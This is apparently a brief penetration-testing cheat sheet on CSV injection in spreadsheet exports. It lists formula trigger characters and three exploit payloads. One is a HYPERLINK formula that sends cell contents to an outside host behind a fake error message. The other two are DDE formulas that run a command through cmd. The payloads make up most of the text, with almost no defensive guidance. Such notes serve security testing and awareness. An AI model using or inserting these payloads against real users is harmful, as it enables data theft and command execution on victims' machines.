# CSV Injection

- Where an app takes user input and injects it into a CSV or excel file without any sanitization
- Excel will give a couple of errors when the file is opened but the user is more likely to trust these errors and open the file 

```
=
+
-
@
```

## Exploits

```
=HYPERLINK("http://myhost.com?leak="&A1&A2,"Error: please click for further information")
=DDE("cmd";"/C calc";"__DdeLink_60_870516294")
=cmd|' /C calc'!A0
```



### Resources

<https://www.contextis.com/en/blog/comma-separated-vulnerabilities>

